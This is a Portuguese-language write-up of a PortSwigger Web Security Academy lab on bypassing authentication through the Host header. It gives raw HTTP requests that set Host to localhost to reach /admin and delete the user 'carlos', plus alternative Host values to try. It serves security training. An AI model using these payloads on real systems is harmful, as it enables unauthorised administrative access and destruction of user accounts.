# Lab 04 — Host Header Authentication Bypass

**Nível:** Apprentice  
**URL:** https://portswigger.net/web-security/host-header/exploiting/lab-host-header-authentication-bypass  
**Categoria:** Host Header

## Objetivo
Explorar lógica de autorização baseada no Host header para acessar o painel admin restrito a localhost.

## Vulnerabilidade
O painel administrativo verifica o header `Host` para determinar se a requisição vem de localhost. Como o header `Host` é controlável pelo usuário, basta modificá-lo para `localhost` para enganar o servidor e obter acesso administrativo.

## Passos para resolver
1. Tente acessar `GET /admin` — resposta informa que o painel é apenas para usuários locais
2. Verifique `GET /robots.txt` — confirma existência de `/admin`
3. No Repeater, modifique o Host header para `localhost`
4. Acesso concedido ao painel administrativo
5. Delete o usuário carlos

## Payload
```http
GET /admin HTTP/1.1
Host: localhost

```

Para deletar carlos:
```http
GET /admin/delete?username=carlos HTTP/1.1
Host: localhost

```

Variações para tentar se `localhost` não funcionar:
```
Host: 127.0.0.1
Host: 0.0.0.0
Host: 0
Host: ::1
Host: admin.internal
Host: internal
```

## Por que funciona
A lógica de autorização do servidor verifica o valor do header `Host` para determinar se a requisição é "interna" (localhost). Os desenvolvedores assumem erroneamente que o header `Host` não pode ser controlado por usuários externos. Na realidade, qualquer cliente HTTP pode definir qualquer valor no header `Host`. Ao simplesmente mudar `Host: LAB-ID.web-security-academy.net` para `Host: localhost`, o servidor acredita que a requisição veio de dentro do próprio servidor e concede acesso ao painel administrativo.
